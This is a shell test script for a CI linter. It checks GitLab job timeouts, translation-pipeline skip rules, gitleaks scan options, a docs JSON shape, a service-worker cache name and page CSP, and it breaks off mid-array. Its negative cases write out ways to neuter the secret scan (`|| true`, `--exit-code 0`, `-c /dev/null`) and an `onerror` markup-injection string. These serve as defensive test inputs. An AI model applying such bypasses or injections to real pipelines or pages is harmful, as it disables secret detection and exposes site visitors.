# Cases p284-p299 (ai/agent-infra#113, "Five minutes. Max."): scan:gitleaks and private-details are the jobs that
# run on the push landing a merge on dev, so each needs a job timeout of 5 minutes or less, set on the job or
# inherited through extends (the last parent wins). An unreadable value, a bare number or no timeout is refused
# (fail closed). Each case first gives both jobs `5m`, then changes one thing, so it fails only for that fault;
# every edit adds a comment line, so the case still changes the file once the committed jobs carry `timeout: 5m`.
tmo_js='
  const drop = (y, job) => y.replace(new RegExp("(\\n" + job + ":\\n(?:[ #].*\\n)*?)  timeout: .*\\n"), "$1");
  const put = (y, job, val) => drop(y, job).replace(new RegExp("(\\n" + job + ":\\n)"), "$1  timeout: " + val + " # case\n");
  const none = (y, job) => drop(y, job).replace(new RegExp("(\\n" + job + ":\\n)"), "$1  # no timeout here\n");
  const via = (y, job, parents) => none(y, job).replace(new RegExp("(\\n" + job + ":\\n)"), "$1  extends: " + parents + "\n");
  const both = (y, v) => put(put(y, "scan:gitleaks", v), "private-details", v);
  const parent = (y, name, v) => y + "\n" + name + ":\n  timeout: " + v + "\n";'
split_pass_case "p284: both jobs with timeout: 5m" $ci "$tmo_js"'
  y = both(y, "5m");'
split_pass_case "p285: both jobs with a timeout of 4m 30s" $ci "$tmo_js"'
  y = both(y, "4m 30s");'
split_pass_case "p286: both jobs with a timeout of 300s" $ci "$tmo_js"'
  y = both(y, "300s");'
split_pass_case "p287: scan:gitleaks 5 minutes and private-details 90 seconds, in words" $ci "$tmo_js"'
  y = put(put(y, "scan:gitleaks", "5 minutes"), "private-details", "90 seconds");'
split_pass_case "p288: both jobs taking timeout: 5m from a hidden parent by extends" $ci "$tmo_js"'
  y = parent(y, ".fast_scan", "5m"); y = via(via(y, "scan:gitleaks", ".fast_scan"), "private-details", "[.fast_scan]");'
split_pass_case "p289: scan:trivy with no timeout (control: only the two landing-push jobs are asked)" $ci "$tmo_js"'
  y = none(both(y, "5m"), "scan:trivy");'
split_case "p290: scan:gitleaks with no timeout" $ci "scan:gitleaks.*5 minutes or less" "$tmo_js"'
  y = none(both(y, "5m"), "scan:gitleaks");'
split_case "p291: private-details with no timeout" $ci "private-details.*5 minutes or less" "$tmo_js"'
  y = none(both(y, "5m"), "private-details");'
split_case "p292: scan:gitleaks with a timeout of 6m" $ci "scan:gitleaks.*5 minutes or less" "$tmo_js"'
  y = put(both(y, "5m"), "scan:gitleaks", "6m");'
split_case "p293: private-details with a timeout of 301s" $ci "private-details.*5 minutes or less" "$tmo_js"'
  y = put(both(y, "5m"), "private-details", "301s");'
split_case "p294: scan:gitleaks with a timeout of 1h" $ci "scan:gitleaks.*5 minutes or less" "$tmo_js"'
  y = put(both(y, "5m"), "scan:gitleaks", "1h");'
split_case "p295: private-details with a timeout the checker cannot read (soon)" $ci "private-details.*5 minutes or less" "$tmo_js"'
  y = put(both(y, "5m"), "private-details", "soon");'
split_case "p296: scan:gitleaks with a bare number as the timeout" $ci "scan:gitleaks.*5 minutes or less" "$tmo_js"'
  y = put(both(y, "5m"), "scan:gitleaks", "300");'
split_case "p297: private-details taking a 6m timeout from a hidden parent by extends" $ci "private-details.*5 minutes or less" "$tmo_js"'
  y = parent(y, ".slow_scan", "6m"); y = via(both(y, "5m"), "private-details", ".slow_scan");'
split_case "p298: scan:gitleaks extending a 5m parent then a 10m one (the last parent wins)" $ci "scan:gitleaks.*5 minutes or less" "$tmo_js"'
  y = parent(parent(y, ".fast_scan", "5m"), ".slow_scan", "10m"); y = via(both(y, "5m"), "scan:gitleaks", "[.fast_scan, .slow_scan]");'
split_pass_case "p299: scan:gitleaks extending a 10m parent then a 5m one (the last parent wins)" $ci "$tmo_js"'
  y = parent(parent(y, ".fast_scan", "5m"), ".slow_scan", "10m"); y = via(both(y, "5m"), "scan:gitleaks", "[.slow_scan, .fast_scan]");'
# Cases p233-p242 (#141): a pipeline started from the web with TRANSLATE=true runs no browser test, no coverage
# and no lint test (the translation does not touch the site's code), but every secret scan still runs. ci-split
# refuses .gitlab-ci.yml when live:firefox, live:chromium, coverage, lint:test or lint:import lack the
# `not_translation` entry (the blocking manual rule entry `if: $CI_PIPELINE_SOURCE == "web" && $TRANSLATE == "true"`,
# `when: manual`, `allow_failure: false`, shared as the alias *not_translation or written out inline; #158 replaced
# `when: never`, which left that pipeline green), or when lint, scan:gitleaks or private-details
# carry it. Each case first gives the five jobs the skip where one lacks it (and adds the anchor if the file has
# none) so it fails only for the one fault under test; the removal cases then take the skip off one job, the
# planting cases put it on one of the three scans. A refusal names .gitlab-ci.yml, the job and "translation".
tr_js='
  const SKIP_IF = "if: $CI_PIPELINE_SOURCE == \"web\" && $TRANSLATE == \"true\"";
  const FIVE = ["live:firefox", "live:chromium", "coverage", "lint:test", "lint:import"];
  const hasSkip = (b) => /^ +- (\*not_translation|if: \$CI_PIPELINE_SOURCE == "web" && \$TRANSLATE == "true")\s*$/m.test(b);
  const edit = (y, job, f) => {
    const m = new RegExp("\\n" + job + ":\\n(?:[ #].*\\n)*").exec(y);
    if (!m) throw new Error("no job " + job);
    const b = f(m[0]);
    if (b === m[0]) throw new Error("nothing changed in " + job);
    return y.slice(0, m.index) + b + y.slice(m.index + m[0].length);
  };
  const addAnchor = (y) => {
    if (y.includes("&not_translation")) return y;
    const r = y.replace(/\n\.not_scheduled: &not_scheduled\n  if: .*\n  when: never\n/, (m) => m + "\n.not_translation: &not_translation\n  " + SKIP_IF + "\n  when: manual\n  allow_failure: false\n");
    if (r === y) throw new Error("no .not_scheduled anchor to put it beside");
    return r;
  };
  const ensure = (y, job) => {
    const m = new RegExp("\\n" + job + ":\\n(?:[ #].*\\n)*").exec(y);
    if (m && hasSkip(m[0])) return y;
    return edit(y, job, (b) => b.replace("    - *not_scheduled\n", "    - *not_translation\n    - *not_scheduled\n"));
  };
  const plant = (y, job, entry) => edit(y, job, (b) => b.replace("    - *not_scheduled\n", entry + "    - *not_scheduled\n"));
  const strip = (y, job) => {
    const m = new RegExp("\\n" + job + ":\\n(?:[ #].*\\n)*").exec(y);
    if (!m) throw new Error("no job " + job);
    const b = m[0].replace("    - *not_translation\n", "").replace("    - " + SKIP_IF + "\n      when: manual\n      allow_failure: false\n", "");
    if (hasSkip(b)) throw new Error("the skip is still on " + job);
    return y.slice(0, m.index) + b + y.slice(m.index + m[0].length);
  };
  const without = (y, job) => { y = addAnchor(y); for (const j of FIVE) if (j !== job) y = ensure(y, j); return strip(y, job); };
  const withFive = (y) => { y = addAnchor(y); for (const j of FIVE) y = ensure(y, j); return y; };'
# <job> names the job whole: "lint" must not be satisfied by a refusal naming lint:test
tr_name() { echo "((^|[^:A-Za-z_-])$1([^:A-Za-z_-]|\$).*translation|translation.*(^|[^:A-Za-z_-])$1([^:A-Za-z_-]|\$))"; }
split_case "p233: live:firefox without the translation skip" $ci "$(tr_name 'live:firefox')" "$tr_js"'
  y = without(y, "live:firefox");'
split_case "p234: live:chromium without the translation skip" $ci "$(tr_name 'live:chromium')" "$tr_js"'
  y = without(y, "live:chromium");'
split_case "p235: coverage without the translation skip" $ci "$(tr_name 'coverage')" "$tr_js"'
  y = without(y, "coverage");'
split_case "p236: lint:test without the translation skip" $ci "$(tr_name 'lint:test')" "$tr_js"'
  y = without(y, "lint:test");'
split_case "p237: lint:import without the translation skip" $ci "$(tr_name 'lint:import')" "$tr_js"'
  y = without(y, "lint:import");'
split_case "p238: lint carrying the translation skip" $ci "$(tr_name 'lint')" "$tr_js"'
  y = plant(withFive(y), "lint", "    - *not_translation\n");'
split_case "p239: scan:gitleaks carrying the translation skip" $ci "$(tr_name 'scan:gitleaks')" "$tr_js"'
  y = plant(withFive(y), "scan:gitleaks", "    - *not_translation\n");'
split_case "p240: private-details carrying the translation skip" $ci "$(tr_name 'private-details')" "$tr_js"'
  y = plant(withFive(y), "private-details", "    - *not_translation\n");'
# the entry written out in the job (not the alias) counts as the skip too
split_case "p241: lint carrying the translation skip written out inline" $ci "$(tr_name 'lint')" "$tr_js"'
  y = plant(withFive(y), "lint", "    - " + SKIP_IF + "\n      when: manual\n      allow_failure: false\n");'
# the real file: the skip is on all five (giving it to them again changes nothing) and ci-split passes it
has_five=0
Y="$(cat "$ci")" JS="$tr_js"'
  y = withFive(y);' node -e '
  const y = process.env.Y;
  if (new Function("y", process.env.JS + "; return y;")(y) !== y) process.exit(3);
' || has_five=1
lint_to_out proxy ci-split
if [ "$rc" -eq 0 ] && [ "$has_five" -eq 0 ]; then
  echo "ok   p242: the committed pipeline with the translation skip on all five passes"
else
  echo "FAIL p242: the committed pipeline with the translation skip on all five passes (exit $rc, want 0; skip missing on one of the five: $has_five)"
  sed 's/^/     /' "$out"
  failed=1
fi
# Cases p243-p246 (#143): scan:gitleaks scans only the history of the commit its pipeline is for. gitleaks' default log
# options are `--all`, so it read every ref in the runner's git directory, other branches GitLab had fetched included; a
# fresh clone (`GIT_STRATEGY: clone`) did not help (pipeline 3813). The command takes `--log-opts="$CI_COMMIT_SHA"` and
# the job keeps `GIT_DEPTH: 0`. ci-split refuses .gitlab-ci.yml when the command lacks the option, passes `--all` to it,
# or the job loses GIT_DEPTH: 0. Each case first gives the job the one it is not testing (as the #141 block gives jobs
# their skip) so it fails only for the one fault under test; the refusal names .gitlab-ci.yml and scan:gitleaks (the job
# may come right after "<file>: ", so the pattern needs no text before it). p243 also puts the flags in another order, so
# its edit changes the file whether or not the committed command already has the option.
gl_js='
  const jobRe = /\nscan:gitleaks:\n(?:[ #].*\n)*/;
  const edit = (y, f) => {
    const m = jobRe.exec(y);
    if (!m) throw new Error("no job scan:gitleaks");
    const b = f(m[0]);
    return y.slice(0, m.index) + b + y.slice(m.index + m[0].length);
  };
  const opt = "--log-opts=\"$CI_COMMIT_SHA\"";
  const cmdRe = /^(    - gitleaks git )(.*)$/m;
  const hasOpt = (b) => b.includes(opt);
  const hasDepth = (b) => /^    GIT_DEPTH: 0\s*$/m.test(b);
  const ensureOpt = (y) => edit(y, (b) => {
    if (hasOpt(b)) return b;
    const r = b.replace(cmdRe, (all, head, rest) => head + "--no-banner --redact --verbose " + opt + " \"$CI_PROJECT_DIR\"");
    if (r === b) throw new Error("scan:gitleaks has no gitleaks git command to put the option on");
    return r;
  });
  const ensureDepth = (y) => edit(y, (b) => {
    if (hasDepth(b)) return b;
    const r = b.replace("  variables:\n", "  variables:\n    GIT_DEPTH: 0\n");
    if (r === b) throw new Error("scan:gitleaks has no variables: to put GIT_DEPTH under");
    return r;
  });
  const setFlags = (y, flags) => edit(y, (b) => {
    const r = b.replace(cmdRe, (all, head, rest) => head + flags + " \"$CI_PROJECT_DIR\"");
    if (r === b) throw new Error("scan:gitleaks has no gitleaks git command to edit");
    return r;
  });
  const stripDepth = (y) => edit(y, (b) => {
    const r = b.replace(/^    GIT_DEPTH:.*\n/m, "");
    if (/^    GIT_DEPTH:/m.test(r)) throw new Error("GIT_DEPTH is still on scan:gitleaks");
    return r;
  });
  const withBoth = (y) => ensureDepth(ensureOpt(y));'
# scan:gitleaks names the job whole: "scan:gitleaks" must not be satisfied by a refusal naming another job
gl_name='(^|[^:A-Za-z_-])scan:gitleaks([^:A-Za-z_-]|$)'
split_case "p243: scan:gitleaks without --log-opts=\"\$CI_COMMIT_SHA\"" $ci "$gl_name" "$gl_js"'
  y = setFlags(withBoth(y), "--verbose --redact --no-banner");'
split_case "p244: scan:gitleaks without GIT_DEPTH: 0" $ci "$gl_name" "$gl_js"'
  y = stripDepth(withBoth(y));'
split_case "p246: scan:gitleaks passing --all to --log-opts" $ci "$gl_name" "$gl_js"'
  y = setFlags(withBoth(y), "--no-banner --redact --verbose --log-opts=\"--all\"");'
# the real file: scan:gitleaks has both (giving them again changes nothing) and ci-split passes it
has_both=0
Y="$(cat "$ci")" JS="$gl_js"'
  y = withBoth(y);' node -e '
  const y = process.env.Y;
  if (new Function("y", process.env.JS + "; return y;")(y) !== y) process.exit(3);
' || has_both=1
lint_to_out proxy ci-split
if [ "$rc" -eq 0 ] && [ "$has_both" -eq 0 ]; then
  echo "ok   p245: the committed pipeline with --log-opts=\"\$CI_COMMIT_SHA\" and GIT_DEPTH: 0 on scan:gitleaks passes"
else
  echo "FAIL p245: the committed pipeline with --log-opts=\"\$CI_COMMIT_SHA\" and GIT_DEPTH: 0 on scan:gitleaks passes (exit $rc, want 0; one of the two missing on scan:gitleaks: $has_both)"
  sed 's/^/     /' "$out"
  failed=1
fi
# Cases p247-p258 (#142): the #141 checks follow every route a rule entry can take into a job, not only a literal
# entry. A secret scan or the lint (lint, scan:gitleaks, private-details) reaching a `when: never` entry that names
# $TRANSLATE is refused by any route: through extends, through !reference to a key of the file (the whole key, or its
# rules), or through a chain of them; and on the five jobs that skip the translation pipeline, an entry reached by
# !reference that can run the job (anything but `when: never`) before `*not_translation` counts as running it. The
# route is built in hidden keys at the end of the file, so the committed jobs stay as they are but for the one edit.
# p247 puts the route through extends, which the check already followed: it must keep refusing.
rt_js="$tr_js"'
  const hidden = (y, name, body) => y + "\n" + name + ":\n" + body;
  const swapRules = (y, job, repl) => edit(y, job, (b) => b.replace(/  rules:\n(?: {4}.*\n)+/, repl));
  const RT = "    - !reference [.not_translation]\n";
  const before = (y, job, entry) => edit(y, job, (b) => b.replace("    - *not_translation\n", entry + "    - *not_translation\n"));'
split_case "p247: lint taking the translation skip by extends" $ci "$(tr_name 'lint')" "$rt_js"'
  y = swapRules(hidden(withFive(y), ".route_rules", "  rules:\n    - *not_translation\n"), "lint", "  extends: .route_rules\n");'
split_case "p248: lint taking the translation skip by !reference to the entry itself" $ci "$(tr_name 'lint')" "$rt_js"'
  y = plant(withFive(y), "lint", RT);'
split_case "p249: scan:gitleaks taking the translation skip by !reference to the rules of a hidden job" $ci "$(tr_name 'scan:gitleaks')" "$rt_js"'
  y = swapRules(hidden(withFive(y), ".route_rules", "  rules:\n    - *not_translation\n"), "scan:gitleaks", "  rules:\n    - !reference [.route_rules, rules]\n    - when: on_success\n");'
split_case "p250: private-details taking the translation skip by !reference to a hidden list" $ci "$(tr_name 'private-details')" "$rt_js"'
  y = swapRules(hidden(withFive(y), ".route_list", "  - *not_translation\n"), "private-details", "  rules:\n    - !reference [.route_list]\n    - when: on_success\n");'
split_case "p251: lint taking the translation skip by !reference to a hidden job whole" $ci "$(tr_name 'lint')" "$rt_js"'
  y = swapRules(hidden(withFive(y), ".route_rules", "  rules:\n    - *not_translation\n"), "lint", "  rules:\n    - !reference [.route_rules]\n    - when: on_success\n");'
split_case "p252: scan:gitleaks taking the translation skip by a chain of two !reference" $ci "$(tr_name 'scan:gitleaks')" "$rt_js"'
  y = hidden(hidden(withFive(y), ".route_rules", "  rules:\n    - *not_translation\n"), ".route_outer", "  rules:\n    - !reference [.route_rules, rules]\n");
  y = swapRules(y, "scan:gitleaks", "  rules:\n    - !reference [.route_outer, rules]\n    - when: on_success\n");'
split_case "p253: live:firefox with a !reference to a rules list that runs it before the translation skip" $ci "$(tr_name 'live:firefox')" "$rt_js"'
  y = before(hidden(withFive(y), ".route_runs", "  rules:\n    - when: on_success\n"), "live:firefox", "    - !reference [.route_runs, rules]\n");'
split_case "p254: coverage with a !reference to a hidden list that runs it before the translation skip" $ci "$(tr_name 'coverage')" "$rt_js"'
  y = before(hidden(withFive(y), ".route_runs", "  - if: $CI_COMMIT_BRANCH\n"), "coverage", "    - !reference [.route_runs]\n");'
split_case "p255: lint:test with a !reference to a rules list that runs it before the translation skip, after one that does not" $ci "$(tr_name 'lint:test')" "$rt_js"'
  y = before(hidden(withFive(y), ".route_runs", "  rules:\n    - if: $CI_PIPELINE_SOURCE == \"schedule\"\n      when: never\n    - when: always\n"), "lint:test", "    - !reference [.route_runs, rules]\n");'
split_case "p256: lint:import with a chain of two !reference to a rules list that runs it before the translation skip" $ci "$(tr_name 'lint:import')" "$rt_js"'
  y = before(hidden(hidden(withFive(y), ".route_runs", "  rules:\n    - when: on_success\n"), ".route_outer", "  rules:\n    - !reference [.route_runs, rules]\n"), "lint:import", "    - !reference [.route_outer, rules]\n");'
split_case "p257: live:chromium with a !reference to an entry that sets no when before the translation skip" $ci "$(tr_name 'live:chromium')" "$rt_js"'
  y = before(hidden(withFive(y), ".route_runs", "  rules:\n    - if: $CI_COMMIT_BRANCH\n"), "live:chromium", "    - !reference [.route_runs, rules]\n");'
# a !reference to entries that can never run the job, before the skip, is no fault: the committed file does this
# with the catch-up and batch-intake snippets (resolved elsewhere); this one is a key of the file itself
split_pass_case "p258: live:firefox with a !reference to a rules list of when: never entries before the translation skip" $ci "$rt_js"'
  y = before(hidden(withFive(y), ".route_never", "  rules:\n    - if: $CI_PIPELINE_SOURCE == \"schedule\"\n      when: never\n"), "live:firefox", "    - !reference [.route_never, rules]\n");'
# Cases p259-p267 (#146): scan:gitleaks has exactly one script line running gitleaks, and it is exactly
# `gitleaks git --no-banner --redact --verbose --log-opts="$CI_COMMIT_SHA" "$CI_PROJECT_DIR"`, the line translate_docs and
# publish_translations use. Each bypass below scans less or nothing while the text --log-opts="$CI_COMMIT_SHA" is still
# on a line with `gitleaks git`: the command only echoed, made to succeed, a config that disables the rules, or a later
# --log-opts that wins over the right one. A refusal names .gitlab-ci.yml and scan:gitleaks.
gx_js="$gl_js"'
  const GL = "gitleaks git --no-banner --redact --verbose " + opt + " \"$CI_PROJECT_DIR\"";
  const setCmd = (y, line) => edit(withBoth(y), (b) => {
    const r = b.replace(/^    - gitleaks git .*$/m, () => line);
    if (r === b) throw new Error("scan:gitleaks has no gitleaks git line to replace");
    return r;
  });'
split_case "p259: scan:gitleaks running gitleaks only as the argument of echo" $ci "$gl_name" "$gx_js"'
  y = setCmd(y, "    - echo gitleaks git --log-opts=\"$CI_COMMIT_SHA\"");'
split_case "p260: scan:gitleaks with || true after the scan" $ci "$gl_name" "$gx_js"'
  y = setCmd(y, "    - " + GL + " || true");'
split_case "p261: scan:gitleaks with --exit-code 0" $ci "$gl_name" "$gx_js"'
  y = setFlags(withBoth(y), "--no-banner --redact --verbose " + opt + " --exit-code 0");'
split_case "p262: scan:gitleaks with -c /dev/null" $ci "$gl_name" "$gx_js"'
  y = setFlags(withBoth(y), "--no-banner --redact --verbose " + opt + " -c /dev/null");'
split_case "p263: scan:gitleaks with a second --log-opts of HEAD~1 after the right one" $ci "$gl_name" "$gx_js"'
  y = setFlags(withBoth(y), "--no-banner --redact --verbose " + opt + " --log-opts=\"HEAD~1\"");'
split_case "p264: scan:gitleaks with a second --log-opts of --max-count=1 after the right one" $ci "$gl_name" "$gx_js"'
  y = setFlags(withBoth(y), "--no-banner --redact --verbose " + opt + " --log-opts=\"--max-count=1\"");'
split_case "p265: scan:gitleaks with a second --log-opts of --branches after the right one" $ci "$gl_name" "$gx_js"'
  y = setFlags(withBoth(y), "--no-banner --redact --verbose " + opt + " --log-opts=\"--branches\"");'
split_case "p266: scan:gitleaks with a second gitleaks line, the right one repeated" $ci "$gl_name" "$gx_js"'
  y = edit(withBoth(y), (b) => b.replace(/^(    - gitleaks git .*\n)/m, (all) => all + all));'
split_case "p267: scan:gitleaks with a second gitleaks line, a scan of another path that carries the right --log-opts" $ci "$gl_name" "$gx_js"'
  y = edit(withBoth(y), (b) => b.replace(/^(    - gitleaks git .*\n)/m, (all) => all + "    - gitleaks git --no-banner --redact --verbose " + opt + " .\n"));'
# Cases p268-p273 (audit finding SEC-2, #158; the ruling names p243-p248, taken by #143 and #142): a pipeline started
# from the web with TRANSLATE=true must not end green with its test jobs unrun. The five jobs skip it with a blocking
# manual entry (`when: manual`, `allow_failure: false`), never `when: never`, and the workflow admits the hand-start on
# dev and the batches only. These cases write the fault, not the fix, so they hold whichever form the file has when
# they run: p268 puts the `when: never` form on the five, p269 writes it inline on one job, p270 writes the blocking
# entry without `allow_failure: false`, p271 widens the workflow admission to any branch, p272 puts the blocking entry
# on a secret scan. p273 is the control: the admission restricted to dev and the batches passes.
sk_js="$tr_js"'
  const NEVER = "    - " + SKIP_IF + "\n      when: never\n";
  const MANUAL = "    - " + SKIP_IF + "\n      when: manual\n      allow_failure: false\n";
  const MANUAL_MAY_FAIL = "    - " + SKIP_IF + "\n      when: manual\n";
  const ANCHOR = /\n\.not_translation: &not_translation\n  if: .*\n  when: .*\n(?:  allow_failure: .*\n)?/;
  const asNever = (y) => {
    y = withFive(y);
    const r = y.replace(ANCHOR, () => "\n.not_translation: &not_translation # the skip that leaves a green pipeline\n  " + SKIP_IF + "\n  when: never\n");
    if (r === y) throw new Error("no .not_translation anchor");
    return r;
  };
  const ADMIT = /^    - if: \$CI_PIPELINE_SOURCE == "web" && \$TRANSLATE == "true".*$/m;
  const admit = (y, text) => {
    const r = y.replace(ADMIT, () => "    - " + text);
    if (r === y) throw new Error("no workflow admission");
    return r;
  };'
split_case "p268: the five jobs skipping the translation pipeline with when: never (a green pipeline with no test)" $ci "$(tr_name 'live:firefox')" "$sk_js"'
  y = asNever(y);'
split_case "p269: coverage carrying the translation skip written out inline with when: never" $ci "$(tr_name 'coverage')" "$sk_js"'
  y = plant(strip(withFive(y), "coverage"), "coverage", NEVER);'
split_case "p270: coverage carrying the blocking translation entry without allow_failure: false" $ci "$(tr_name 'coverage')" "$sk_js"'
  y = plant(strip(withFive(y), "coverage"), "coverage", MANUAL_MAY_FAIL);'
split_case "p271: the workflow admitting the hand-started translation on any branch" $ci "workflow" "$sk_js"'
  y = admit(y, "if: \$CI_PIPELINE_SOURCE == \"web\" \&\& \$TRANSLATE == \"true\" # on any branch");'
split_case "p272: scan:gitleaks carrying the blocking translation entry" $ci "$(tr_name 'scan:gitleaks')" "$sk_js"'
  y = plant(withFive(y), "scan:gitleaks", MANUAL);'
# control: the owner hand-start on dev or a batch stays admitted (the same text as the two translation jobs rules)
split_pass_case "p273: the workflow admitting the hand-started translation on dev, batch-a and batch-b only" $ci "$sk_js"'
  y = admit(y, "if: \$CI_PIPELINE_SOURCE == \"web\" \&\& \$TRANSLATE == \"true\" \&\& \$CI_COMMIT_BRANCH =~ /^(dev|batch-a|batch-b)\$/ # dev and the batches");'
# Cases (d1)-(d3) judge the section "the imported docs have the shape the import
# writes" (issue #18): the pad draws the index's colour and ids into innerHTML.
# shape_case <label> <file> <js>: <js> edits the parsed JSON j of the file.
shape_case() {
  F="assets/docs/$2" JS="$3" node -e '
    const fs = require("fs"); const j = JSON.parse(fs.readFileSync(process.env.F, "utf8"));
    new Function("j", process.env.JS)(j); fs.writeFileSync(process.env.F, JSON.stringify(j));
  ' || { echo "FAIL $1 (the test edit did not apply)"; failed=1; return; }
  commit_all "$1"
  lint_to_out docs-shape
  if [ "$rc" -eq 1 ] && grep -i '^==' "$out" | grep -iq 'shape the import writes' && grep -q "$2" "$out"; then
    echo "ok   $1 fails"
  else
    echo "FAIL $1 fails (exit $rc, want 1 naming $2)"
    sed 's/^/     /' "$out"
    failed=1
  fi
  git reset -q --hard HEAD~1
}
shape_case "an index colour carrying markup" index.json 'j.sources[0].c = "#fff\"><img src=x onerror=alert(1)>";'
shape_case "an index slug carrying a quote" index.json 'j.sources[1].slug = "a\"b";'
shape_case "a page section id with a space" readme.json 'j.sections[0].id = "a b";'
git rm -q assets/docs/security.json
commit_all "a page missing"
lint_to_out docs-index docs-shape
if [ "$rc" -eq 1 ] && grep -q "security.json" "$out"; then
  echo "ok   a page missing from assets/docs fails"
else
  echo "FAIL a page missing from assets/docs fails (exit $rc)"
  failed=1
fi
git reset -q --hard HEAD~1

# Case (s): the committed tree as it is -> the section runs and passes.
lint_to_out
if [ "$rc" -eq 0 ] && grep -i '^==' "$out" | grep -iq 'docs import is split'; then
  echo "ok   the committed pipeline passes the split-import section"
else
  echo "FAIL the committed pipeline passes the split-import section (exit $rc, want 0 with a == heading naming the split import)"
  sed 's/^/     /' "$out"
  failed=1
fi

# Cases (m1)-(m7) judge the section for the service worker's picture cache name.
# media_name prints the name sw.js must carry in this scratch tree: orbit-media-
# and the first 12 hex characters of the SHA-256 of one line "<path> <blob sha>"
# per tracked file whose name ends in a picture or font extension (the regex
# isMedia in sw.js), outside assets/docs/, sorted by path in byte order.
media_name() {
  node -e '
    const { execFileSync } = require("child_process");
    const rows = execFileSync("git", ["ls-files", "-s", "-z"]).toString("utf8").split("\0").filter(Boolean)
      .map((r) => { const m = /^\d+ ([0-9a-f]+) \d\t([\s\S]*)$/.exec(r); return { sha: m[1], path: m[2] }; })
      .filter((r) => /\.(webp|png|jpe?g|gif|svg|exr|woff2?)$/i.test(r.path) && !r.path.startsWith("assets/docs/"))
      .sort((a, b) => Buffer.compare(Buffer.from(a.path), Buffer.from(b.path)));
    const body = rows.map((r) => r.path + " " + r.sha + "\n").join("");
    console.log("orbit-media-" + require("crypto").createHash("sha256").update(body).digest("hex").slice(0, 12));
  '
}
# set MEDIA in sw.js to the given name (or to the correct one) and commit
set_media() {
  sed -E "s/(const MEDIA = )\"[^\"]*\"/\\1\"$1\"/" sw.js > sw.js.new && mv sw.js.new sw.js
  commit_all "MEDIA $1"
}
# expect_media_fail <label>: lint exits 1, names sw.js and prints the expected name
expect_media_fail() {
  want=$(media_name)
  lint_to_out media
  if [ "$rc" -eq 1 ] && grep -q "sw.js" "$out" && grep -qF "$want" "$out"; then
    echo "ok   $1 fails"
  else
    echo "FAIL $1 fails (exit $rc, want 1 naming sw.js and $want)"
    sed 's/^/     /' "$out"
    failed=1
  fi
}
# expect_media_pass <label>: lint passes as a whole (the tree is otherwise clean)
expect_media_pass() {
  lint_to_out
  if [ "$rc" -eq 0 ]; then
    echo "ok   $1 passes"
  else
    echo "FAIL $1 passes (exit $rc, want 0; expected name $(media_name))"
    sed 's/^/     /' "$out"
    failed=1
  fi
}
pic=$(git ls-files | grep -E '\.png$' | grep -v '^assets/docs/' | head -1)

# Case (m1): the name the tree committed with is not the digest of its pictures -> fails.
set_media "orbit-media-0000000000000"
expect_media_fail "a MEDIA that is not the digest of the pictures"
git reset -q --hard HEAD~1

# Case (m2)/(b): MEDIA set to the correct name for this tree -> the section passes.
set_media "$(media_name)"
expect_media_pass "MEDIA set to the correct name"

# Case (m3)/(a): a picture changed, MEDIA left alone -> fails, naming sw.js and the new expected name.
printf 'changed' >> "$pic"
commit_all "change a picture"
expect_media_fail "a changed picture with MEDIA unchanged"
git reset -q --hard HEAD~1

# Case (m4): a picture added outside assets/docs/ -> fails likewise.
cp "$pic" assets/img/added-picture.png
commit_all "add a picture"
expect_media_fail "an added picture with MEDIA unchanged"
git reset -q --hard HEAD~1

# Case (m5): a picture removed (one no page names, so no other check fails) -> fails likewise.
git rm -q assets/door/img/dawn/lights-strip-120.webp
commit_all "remove a picture"
expect_media_fail "a removed picture with MEDIA unchanged"
git reset -q --hard HEAD~1

# Case (m6)/(c): a change only under assets/docs/ (the nightly import owns it) -> passes.
node -e '
  const fs = require("fs");
  const j = JSON.parse(fs.readFileSync("assets/docs/readme.json", "utf8"));
  j.sections[0].summary = "a changed summary";
  fs.writeFileSync("assets/docs/readme.json", JSON.stringify(j));
'
commit_all "change a page under assets/docs"
expect_media_pass "a change only under assets/docs/"
git reset -q --hard HEAD~1

# Case (m6b): a picture file added under assets/docs/ is not counted in the name. The
# shape check ("not a file the import writes") rightly fails that tree, so this case
# only asks that the cache-name check says nothing: no sw.js in the output.
cp "$pic" assets/docs/imported-picture.png
commit_all "add a picture under assets/docs"
lint_to_out
if ! grep -q "sw.js" "$out"; then
  echo "ok   a picture added under assets/docs/ is not counted in the cache name"
else
  echo "FAIL a picture added under assets/docs/ is not counted in the cache name (want no mention of sw.js)"
  sed 's/^/     /' "$out"
  failed=1
fi
git reset -q --hard HEAD~1

# Case (m7): a change to a file that is not a picture -> passes.
printf '\n' >> README.md
commit_all "change a document"
expect_media_pass "a change to a non-picture file"
git reset -q --hard HEAD~1

# Case (m8): assets/img/docs/ is not assets/docs/: a picture changed there still fails.
dpic=$(git ls-files assets/img/docs | grep -iE '\.(webp|png|jpe?g|gif|svg)$' | head -1)
printf 'changed' >> "$dpic"
commit_all "change a picture under assets/img/docs"
expect_media_fail "a changed picture under assets/img/docs/"
git reset -q --hard HEAD~1

# Cases (c0)-(c8) judge the section for the pages' Content-Security-Policy (audit #12). GitHub Pages cannot send
# headers, so index.html, 404.html and install.html each carry the policy in a <meta http-equiv="Content-Security-Policy">.
# The pages in the scratch tree are rewritten here, by a small node program, to the policy the owner decided on, so
# these cases do not depend on the real pages carrying it yet (c8 alone judges the real ones). The program puts the
# meta straight after <meta charset> (a meta policy covers only what follows it), hashes every inline script of the
# page into script-src, and, for a fault, applies one change to one page (FAULT_PAGE) given by environment variables.
cspjs=$(mktemp)
cat > "$cspjs" <<'CSPJS_EOF'
const fs = require("fs");
const crypto = require("crypto");
const E = process.env;
const strip = (h) => h.replace(/[ \t]*<meta\s+http-equiv=["']Content-Security-Policy["'][^>]*>[ \t]*\n?/gi, "");
const inline = (h) => [...h.matchAll(/<script\b([^>]*)>([\s\S]*?)<\/script>/gi)].filter((m) => !/\bsrc\s*=/i.test(m[1])).map((m) => m[2]);
const hash = (t) => "'sha256-" + crypto.createHash("sha256").update(t, "utf8").digest("base64") + "'";
for (const page of ["index.html", "404.html", "install.html"]) {
  const bad = E.FAULT_PAGE === page;
  let h = strip(fs.readFileSync(page, "utf8"));
  const hs = inline(h).map(hash);
  if (bad && E.NOHASH) hs.shift();
  if (bad && E.STALE) hs.push("'sha256-AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA='");
  const src = ["'self'", ...hs];
  if (bad && E.UNSAFE) src.splice(1, 0, `'${E.UNSAFE}'`);
  let parts = [
    "default-src 'self'", "script-src " + src.join(" "),
    "style-src 'self' 'unsafe-inline'", "font-src 'self'",
    "img-src 'self' data: blob:", "connect-src 'self'", "worker-src 'self'",
